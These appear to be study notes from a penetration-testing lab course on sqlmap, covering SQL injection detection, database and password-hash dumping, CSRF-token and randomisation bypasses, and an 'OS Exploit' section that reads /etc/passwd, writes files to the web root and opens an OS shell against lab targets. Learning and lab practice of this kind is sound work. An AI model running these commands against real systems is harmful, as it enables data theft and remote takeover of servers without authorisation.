Tool which automatically detect and exploit SQLi

```
sqlmap -u "http://www.example.com/vuln.php?id=1" --batch
```

--batch = runs the tool in non-interactive mode meaning it does not stop for user input.

#### GET/POST DATA
GET
```
sqlmap 'http://www.example.com/?id=1' -H 'User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:80.0) Gecko/20100101 Firefox/80.0' -H 'Accept: image/webp,*/*' -H 'Accept-Language: en-US,en;q=0.5' --compressed -H 'Connection: keep-alive' -H 'DNT: 1'
```

POST
```
sqlmap 'http://www.example.com/' --data 'uid=1&name=test'
```
In this case the uid and name will be tested for SQLi.
But if we have confirmed that x field is vulnerable to SQLi then we can narrow it down to using -p flag or *
```
sqlmap 'http://www.example.com/' --data 'uid=1*&name=test'
```

### --dump flag is useful too.


```
sqlmap -u 'http://154.57.164.69:41333/case3.php'   --cookie='id=1*'   --batch   --dump
```

```
sqlmap 'http://154.57.164.82:42084/case5.php?id=1' --batch --risk 3 --dump
```

```
sqlmap 'http://154.57.164.82:42084/case6.php?col=id' -p col --batch --risk=3 --dump --prefix='`)' --level 4
```



#### Database Enumeration
Enumeration is done after successful injection detection.
```
--banner = Database version
--current-user 
--current-db
--is-dba = Check if Admin priv
```

#### Table Enumeration
After finding the current db you can move towards the tables using the flag 
```
--table
and -D dbname flag to tell db
```

After knowing tables you can do 
```
sqlmap -u "target" --dump -T tablename -D dbname
```

--schema flag to get all the structures of db architecture.

When searching anything specific what we can do is 
--search -T user == It will search for tables like  user
--search -C pass == Cols



#### Password Enumeration and Cracking
--passwords = Database Account Password Hashes

==🟡--dump -all performs everything==

#### Anti-CSRF
First obtain the token using curl -i "target"
Once you have the token
```
sqlmap -u "http://TARGET/" \
--data="id=1&t0ken=MdvUCl12GWQbYQ2qDoPBVKzeAOAYHNGMq8Cie3qmZ8" \
--csrf-token="t0ken" \
--batch
```

#### Value Randomize Bypass
```
sqlmap -u "http://154.57.164.80:30129/case9.php?id=1*&uid=2825540954" --randomize=uid --batch --dump
```

#### random agent
I dont understand when to use it but you use it based on given clues and given indications. If web is returning 200 but still no output and things like that so give it a try
```
sqlmap -u "http://154.57.164.80:30129/case10.php" --data 'id=1' --batch --dump --random-agent
```

#### scripts
```
sqlmap -u "http://154.57.164.80:30129/case11.php?id=1*" --batch --dump --tamper=between -D testdb -T flag11
```


## OS Exploit
## **1. Check DBA privileges**

Find out whether the current database user has DBA (Database Administrator) privileges.

```
sqlmap -u "TARGET?id=1" --is-dba
```

Possible results:

```
current user is DBA: True
```

or

```
current user is DBA: False
```

- `True`: User has DBA privileges.
    
- `False`: User does not have DBA privileges.
    

**Why important?** DBA privileges increase the likelihood that file read/write operations will be permitted.

## **2. Read files from the remote server**

Use `--file-read` to retrieve a local file from the target server.

```
sqlmap -u "TARGET?id=1" --file-read "/etc/passwd"
```

Example: Read the HTB flag:

```
sqlmap -u "TARGET?id=1" --file-read "/var/www/html/flag.txt"
```

SQLMap saves retrieved files locally under:

```
~/.local/share/sqlmap/output/TARGET/files/
```

Read the downloaded file:

```
cat ~/.local/share/sqlmap/output/TARGET/files/_etc_passwd
```

**Remember:**

- `--file-read`: Reads files from the remote filesystem.
    
- Requires appropriate DBMS privileges and filesystem access.
    

## **3. Write files to the remote server**

Two important options:

|Option|Purpose|
|---|---|
|`--file-write`|Specifies the local file to upload|
|`--file-dest`|Specifies the destination path on the remote server|

Create a local file:

```
echo "test content" > test.txt
```

Write it to the remote server:

```
sqlmap -u "TARGET?id=1" \
--file-write "test.txt" \
--file-dest "/var/www/html/test.txt"
```

**Important requirements:**

- Appropriate database privileges.
    
- Write permissions on the destination directory.
    
- MySQL `secure_file_priv` configuration must permit the operation.
    

## **4. OS Command Execution**

SQLMap provides `--os-shell` to attempt to obtain an interactive operating-system shell through SQL injection.

```
sqlmap -u "TARGET?id=1" --os-shell
```

Example commands inside the shell:

```
whoami
```

```
id
```

```
pwd
```

```
ls -la
```

Exit the shell:

```
x
```

or

```
q
```

### **Important: SQLMap injection techniques**

SQLMap may attempt different techniques to obtain command execution.

The lesson demonstrates that UNION-based execution can fail to retrieve command output.

It then demonstrates error-based injection:

```
sqlmap -u "TARGET?id=1" --os-shell --technique=E
```

`--technique=E` tells SQLMap to use error-based SQL injection.

